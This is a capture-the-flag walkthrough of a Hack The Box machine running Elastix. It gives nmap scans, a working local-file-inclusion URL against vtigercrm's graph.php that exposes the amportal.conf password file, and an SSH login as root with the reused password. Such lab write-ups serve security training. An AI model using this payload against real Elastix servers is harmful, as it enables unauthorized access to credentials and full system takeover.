### HTB Bashed

![Title Pic](/Images/HTB11Beep/pic1.png)

This was a super easy and quick one so this one is going up quickly.

This one reminded me that always trying the easiest thing can get you quick wins.

`nmap -p- -T4 10.129.229.183` gives the following

![quick nmap](/Images/HTB11Beep/pic2.png)

That's a lot!!  Whole bunch of things going on.

`sudo nmap -sC -sV -p 22,25,80,110,111,143,443,857,993,995,3306,4190,4445,4559,5038,10000 10.129.229.183` gives us a whole host of results.  In a pentest, we would look through all of these and see what we can find.  Let's look at the quick stuff first though.

80 and 443, along with 10000, give back http stuff.  10000 is actually a login page.  We're more focused on the web page though.  (Side note, on this machine, I had to enable TLSv1 as this is the version this page uses)

![website](/Images/HTB11Beep/pic3.png)

Something called `Elastix`.  Looking that up, we find a lot of things.  Again for brevity, we're going to focus on one in particular.

`https://www.exploit-db.com/exploits/37637` gives info for a LFI vulnerability.  Looks like if you go to the site itself and follow it with...

`/vtigercrm/graph.php?current_language=../../../../../../../..//etc/amportal.conf%00&module=Accounts&action`

This will give you the config file for amportal (what Elastix is using).

![LFI Vuln](/Images/HTB11Beep/pic4.png)

Looks like we have some passwords being reused.  If that's the case, I wonder where else they used this password.  SSH anyone?

```
ssh root@10.129.229.183              
The authenticity of host '10.129.229.183 (10.129.229.183)' can't be established.
RSA key fingerprint is: SHA256:Ip2MswIVDX1AIEPoLiHsMFfdg1pEJ0XXD5nFEjki/hI
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.229.183' (RSA) to the list of known hosts.
root@10.129.229.183's password: 

Last login: Wed Nov 15 12:55:38 2023

Welcome to Elastix 
----------------------------------------------------

To access your Elastix System, using a separate workstation (PC/MAC/Linux)
Open the Internet Browser using the following URL:
http://10.129.229.183

[root@beep ~]# 
[root@beep ~]# whoami
root
```

![Both Flags](/Images/HTB11Beep/pic5.png)

And THAT is why you don't reuse passwords.  Especially for admin accounts.  Way too easy lol.  Thanks for reading.

Until the next hack :)